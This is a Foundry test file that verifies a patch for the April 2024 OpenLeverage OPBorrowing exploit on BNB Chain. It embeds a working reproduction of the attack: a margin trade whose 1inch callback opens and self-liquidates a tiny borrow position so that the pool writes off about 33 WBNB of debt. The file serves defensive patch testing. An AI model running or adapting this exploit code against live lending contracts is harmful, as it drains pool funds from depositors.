// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the OpenLeverage OPBorrowing exploit (April 2024, BSC).
//
// The bug: OpenLevV1 (margin trading) and OPBorrowing (collateralized borrowing) borrow
// from the same LPool, and the pool keeps ONE debt balance per address. OPBorrowing's
// liquidate() takes the borrower's whole pool debt as its position's debt and, when the
// collateral cannot cover it, ends the account's debt with repayBorrowEndByOpenLev().
// The controller keeps the two products apart with a single check in borrow()
// (activeTrades[borrower].held == 0), but marginTrade() books `held` only AFTER its
// swap, and the 1inch swap calls an attacker-chosen executor. From that callback the
// attacker opens a 1,000,000-wei-collateral OPBorrowing position on top of the 33.13 WBNB
// margin-trade debt, liquidates it, and the pool writes the margin debt off.
//
// The fix (patch/fix.diff): OPBorrowing.borrow() reverts with BMB when a borrower that
// has no collateral in the market already owes the borrow pool. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain contract's
// exact settings (immutables carried over), built by crypto-training's
// scripts/build-poc-patch.mjs; it is the same code the EVM Playground runs as "Patched".
//
// Run offline: _shared/run_poc.sh 2024-04-OpenLeverage2_exp --match-path test/OpenLeverage2_patch.sol -vv

interface IOpenLev {
    function activeTrades(address, uint16, bool)
        external
        view
        returns (uint256 deposited, uint256 held, bool depositToken, uint128 lastBlockNum);
    function markets(uint16)
        external
        view
        returns (
            address pool0,
            address pool1,
            address token0,
            address token1,
            uint16 marginLimit,
            uint16 feesRate,
            uint16 priceDiffientRatio,
            address priceUpdater,
            uint256 pool0Insurance,
            uint256 pool1Insurance
        );
    function payoffTrade(uint16 marketId, bool longToken) external payable;
    function marginTrade(
        uint16 marketId,
        bool longToken,
        bool depositToken,
        uint256 deposit,
        uint256 borrow,
        uint256 minBuyAmount,
        bytes memory dexData
    ) external payable returns (uint256);
}

interface ILPool is ICErc20Delegate {
    function availableForBorrow() external view returns (uint256);
    function borrowBehalf(address borrower, uint256 borrowAmount) external;
}

interface IXOLE is IERC20 {
    function create_lock(uint256 _value, uint256 _unlock_time) external;
}

interface IOPBorrowing {
    function borrow(uint16 marketId, bool collateralIndex, uint256 collateral, uint256 borrowing) external payable;
    function repay(uint16 marketId, bool collateralIndex, uint256 repayAmount, bool isRedeem)
        external
        payable
        returns (uint256);
    function liquidate(uint16 marketId, bool collateralIndex, address borrower) external;
    function activeCollaterals(address borrower, uint16 marketId, bool collateralIndex) external view returns (uint256);
}

IERC20 constant USDC_TOKEN = IERC20(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
IERC20 constant BUSDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant WBNB_TOKEN = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant OLE = IERC20(0xB7E2713CF55cf4b469B5a8421Ae6Fc0ED18F1467);
IXOLE constant XOLE = IXOLE(0x71F1158D76aF5B6762D5EbCdEE19105eab2C77d2);
ILPool constant WBNB_POOL = ILPool(payable(0x7c5e04894410e98b1788fbdB181FfACbf8e60617));
Uni_Pair_V2 constant USDC_OLE = Uni_Pair_V2(0x44f508dcDa27E8AFa647cD978510EAC5e63E16a4);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IOpenLev constant OPEN_LEV = IOpenLev(0x6A75aC4b8d8E76d15502E69Be4cb6325422833B4);
IOPBorrowing constant OP_BORROWING = IOPBorrowing(0xF436F8FE7B26D87eb74e5446aCEc2e8aD4075E47);
address constant OP_BORROWING_IMPL = 0xd3150b1242315e16845Fe21b536F53A82B6B85a5; // the vulnerable logic
uint16 constant MARKET_ID = 24;

/// The DeFiHackLabs attack from test/OpenLeverage2_exp.sol (same calls, same amounts),
/// moved into its own contract and split at its two transactions.
contract OL2Attacker {
    struct SwapDescription {
        address srcToken;
        address dstToken;
        address srcReceiver;
        address dstReceiver;
        uint256 amount;
        uint256 minReturnAmount;
        uint256 flags;
    }

    uint256 public marginBorrowed;

    /// TX1: 1-wei xOLE lock, marginTrade through an attacker-chosen 1inch executor whose
    /// callback calls borrow() below, then liquidate the attacker's own position.
    function tx1() external payable {
        USDC_TOKEN.approve(address(ROUTER), type(uint256).max);
        BUSDT_TOKEN.approve(address(ROUTER), type(uint256).max);

        _wbnbToOle();
        OLE.transfer(address(USDC_OLE), OLE.balanceOf(address(this)));
        USDC_TOKEN.transfer(address(USDC_OLE), USDC_TOKEN.balanceOf(address(this)));
        USDC_OLE.mint(address(this));
        USDC_OLE.approve(address(XOLE), USDC_OLE.balanceOf(address(this)));
        XOLE.create_lock(1, 1_814_400 + block.timestamp);

        (,,,, uint16 marginLimit,,,,,) = OPEN_LEV.markets(MARKET_ID);
        (bool ok,) = address(WBNB_POOL).call(abi.encodeWithSignature("accrueInterest()"));
        require(ok, "Call to accrueInterest() not successful");

        address[] memory path = new address[](3);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(BUSDT_TOKEN);
        path[2] = address(WBNB_TOKEN);
        uint256[] memory amountsOut = ROUTER.getAmountsOut(address(this).balance, path);
        uint256 amountToBorrow = (amountsOut[2] * 3000) / marginLimit;
        marginBorrowed = amountToBorrow;
        uint256[] memory amounts = _wbnbToBusdt();
        BUSDT_TOKEN.approve(address(OPEN_LEV), amounts[1]);

        Executor executor = new Executor();
        SwapDescription memory desc = SwapDescription({
            srcToken: address(WBNB_TOKEN),
            dstToken: address(BUSDT_TOKEN),
            srcReceiver: address(executor),
            dstReceiver: address(OPEN_LEV),
            amount: amountToBorrow,
            minReturnAmount: 1,
            flags: 4
        });
        bytes memory data =
            abi.encode(address(this), address(WBNB_TOKEN), address(BUSDT_TOKEN), 65_560, address(OP_BORROWING));
        bytes memory swapData =
            abi.encodeWithSelector(bytes4(0x12aa3caf), address(executor), desc, bytes(""), data);
        bytes memory dexData = abi.encodePacked(bytes5(hex"1500000002"), swapData); // dex 0x15 = 1inch

        OPEN_LEV.marginTrade(MARKET_ID, true, true, amountsOut[1], amountToBorrow, 0, dexData);
        OP_BORROWING.liquidate(MARKET_ID, true, address(this));
    }

    /// TX2 (a later block): close the margin trade. The pool debt it should repay is gone.
    function tx2() external {
        OPEN_LEV.payoffTrade(MARKET_ID, true);
    }

    /// Called by the Executor from inside the 1inch swap, while marginTrade() is running.
    function borrow() external {
        BUSDT_TOKEN.approve(address(OP_BORROWING), type(uint256).max);
        OP_BORROWING.borrow(MARKET_ID, true, 1_000_000, 0);
    }

    receive() external payable {}

    function _wbnbToOle() private {
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(USDC_TOKEN);
        ROUTER.swapETHForExactTokens{value: 0.01 ether}(100, path, address(this), block.timestamp);
        path[0] = address(USDC_TOKEN);
        path[1] = address(OLE);
        ROUTER.swapTokensForExactTokens(100, 100, path, address(this), block.timestamp);
    }

    function _wbnbToBusdt() private returns (uint256[] memory amounts) {
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(BUSDT_TOKEN);
        amounts = ROUTER.swapExactETHForTokens{value: address(this).balance}(0, path, address(this), block.timestamp);
    }
}

contract Executor {
    address private immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function execute(address) external {
        WBNB_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(BUSDT_TOKEN);
        ROUTER.swapExactTokensForTokens(WBNB_TOKEN.balanceOf(address(this)), 1, path, msg.sender, block.timestamp);
        (bool success,) = owner.call(abi.encodeWithSignature("borrow()"));
        require(success, "Call to borrow not successful");
    }
}

contract OpenLeverage2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd3150b1242315e16845fe21b536f53a82b6b85a5.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_470_328);
        vm.label(address(OPEN_LEV), "OpenLevV1");
        vm.label(address(OP_BORROWING), "OPBorrowing");
        vm.label(address(WBNB_POOL), "LPool(WBNB)");
    }

    function _applyPatch() internal {
        vm.etch(OP_BORROWING_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (OL2Attacker attacker) {
        attacker = new OL2Attacker();
        vm.deal(address(attacker), 5 ether); // the PoC's deal(address(this), 5 ether)
        // Dust BUSDT for the 1,000,000-wei collateral (the Playground setup gives the same 10,000,000 wei):
        // the Executor's swap sends its BUSDT to the 1inch router, not to the attacker.
        deal(address(BUSDT_TOKEN), address(attacker), 10_000_000);
    }

    /// Control: on the original code the margin-trade debt is written off by the self-liquidation,
    /// and in a later block the attacker closes the trade without repaying anything.
    function test_vulnerable_marginDebtWrittenOff() public {
        OL2Attacker attacker = _newAttacker();
        attacker.tx1();

        uint256 debtAfterTx1 = WBNB_POOL.borrowBalanceStored(address(attacker));
        (, uint256 held,,) = OPEN_LEV.activeTrades(address(attacker), MARKET_ID, true);
        emit log_named_decimal_uint("vulnerable: WBNB borrowed by marginTrade", attacker.marginBorrowed(), 18);
        emit log_named_decimal_uint("vulnerable: attacker's pool debt after TX1", debtAfterTx1, 18);
        emit log_named_decimal_uint("vulnerable: margin position still held (shares)", held, 18);
        assertGt(attacker.marginBorrowed(), 30 ether, "marginTrade borrowed ~33 WBNB");
        assertEq(debtAfterTx1, 0, "the margin-trade debt was written off");
        assertGt(held, 0, "while the margin position stays open");

        // TX2, three blocks later (vm.roll keeps TX1's state, unlike the PoC's vm.rollFork).
        vm.roll(block.number + 3);
        uint256 busdtBefore = BUSDT_TOKEN.balanceOf(address(attacker));
        uint256 wbnbBefore = WBNB_TOKEN.balanceOf(address(attacker));
        attacker.tx2();
        uint256 busdtOut = BUSDT_TOKEN.balanceOf(address(attacker)) - busdtBefore;
        emit log_named_decimal_uint("vulnerable: BUSDT paid out by payoffTrade", busdtOut, 18);
        assertEq(WBNB_TOKEN.balanceOf(address(attacker)), wbnbBefore, "payoffTrade took no WBNB repayment");
        assertGt(busdtOut, 20_000 ether, "attacker closes the trade and keeps the whole position");
    }

    /// Patched: the same attack reverts when the callback tries to open the OPBorrowing position;
    /// no debt is written off and the pool keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        OL2Attacker attacker = _newAttacker();
        uint256 poolCashBefore = WBNB_POOL.getCash();
        uint256 poolBorrowsBefore = WBNB_POOL.totalBorrows();

        vm.expectRevert(bytes("Call to borrow not successful"));
        attacker.tx1();

        emit log_named_decimal_uint("patched: pool cash before", poolCashBefore, 18);
        emit log_named_decimal_uint("patched: pool cash after", WBNB_POOL.getCash(), 18);
        assertEq(WBNB_POOL.getCash(), poolCashBefore, "pool keeps its WBNB");
        assertEq(WBNB_POOL.totalBorrows(), poolBorrowsBefore, "no borrow is opened or written off");
        assertEq(WBNB_POOL.borrowBalanceStored(address(attacker)), 0, "attacker owes nothing and got nothing");
        assertEq(OP_BORROWING.activeCollaterals(address(attacker), MARKET_ID, true), 0, "no OPBorrowing position");
        (, uint256 held,,) = OPEN_LEV.activeTrades(address(attacker), MARKET_ID, true);
        assertEq(held, 0, "no margin position");
        assertEq(address(attacker).balance, 5 ether, "attacker keeps only its seed");
    }

    /// The guard itself: an address that owes the pool through a margin trade cannot open a position
    /// (here the debt is created directly with borrowBehalf from OpenLevV1, the pool's other borrower).
    function test_patched_borrowerWithForeignDebtRejected() public {
        _applyPatch();
        address trader = makeAddr("trader");
        vm.prank(address(OPEN_LEV));
        WBNB_POOL.borrowBehalf(trader, 1 ether);
        assertGt(WBNB_POOL.borrowBalanceStored(trader), 0);
        deal(address(BUSDT_TOKEN), trader, 1 ether);
        vm.startPrank(trader);
        BUSDT_TOKEN.approve(address(OP_BORROWING), type(uint256).max);
        vm.expectRevert(bytes("BMB"));
        OP_BORROWING.borrow(MARKET_ID, true, 1_000_000, 0);
        vm.stopPrank();
    }

    /// The patch keeps OPBorrowing working for honest users: deposit, borrow, borrow more, repay in full.
    /// (WBNB is the pool's wETH: OPBorrowing pays it out and takes repayments as native BNB.)
    function test_patched_borrowAndRepayStillWork() public {
        _applyPatch();
        // The offline snapshot holds only the slots the PoC read; OPBorrowing's borrow-cap check also reads
        // twaLiquidity[24] (slot 9), which the PoC never touches. Restore its on-chain value at block 37,470,328
        // (8,135.77 WBNB / 4,962,110.07 BUSDT, read from a BSC archive node).
        bytes32 twaSlot = keccak256(abi.encode(uint256(MARKET_ID), uint256(9)));
        vm.store(address(OP_BORROWING), twaSlot, bytes32(uint256(8135768983558848284172)));
        vm.store(address(OP_BORROWING), bytes32(uint256(twaSlot) + 1), bytes32(uint256(4962110074753967476587801)));

        address alice = makeAddr("alice");
        deal(address(BUSDT_TOKEN), alice, 2_000 ether);
        vm.startPrank(alice);
        BUSDT_TOKEN.approve(address(OP_BORROWING), type(uint256).max);

        OP_BORROWING.borrow(MARKET_ID, true, 1_000 ether, 0.5 ether); // 1,000 BUSDT collateral, borrow 0.5 WBNB
        emit log_named_decimal_uint("patched: alice received BNB", alice.balance, 18);
        assertGt(alice.balance, 0.49 ether, "borrowed WBNB (minus the borrow fee) paid out");
        assertEq(WBNB_POOL.borrowBalanceStored(alice), 0.5 ether, "pool records alice's debt");

        // An existing position can keep borrowing: the guard only applies to a fresh position.
        OP_BORROWING.borrow(MARKET_ID, true, 500 ether, 0.1 ether);
        assertEq(WBNB_POOL.borrowBalanceStored(alice), 0.6 ether, "second borrow on the same position");
        assertGt(OP_BORROWING.activeCollaterals(alice, MARKET_ID, true), 0, "position open");

        vm.deal(alice, 0.6 ether);
        uint256 busdtBefore = BUSDT_TOKEN.balanceOf(alice);
        OP_BORROWING.repay{value: 0.6 ether}(MARKET_ID, true, 0.6 ether, false);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice collateral returned (BUSDT)", BUSDT_TOKEN.balanceOf(alice) - busdtBefore, 18);
        assertEq(WBNB_POOL.borrowBalanceStored(alice), 0, "debt repaid");
        assertEq(OP_BORROWING.activeCollaterals(alice, MARKET_ID, true), 0, "position closed");
        assertApproxEqAbs(BUSDT_TOKEN.balanceOf(alice) - busdtBefore, 1_500 ether, 1, "collateral returned");
    }
}
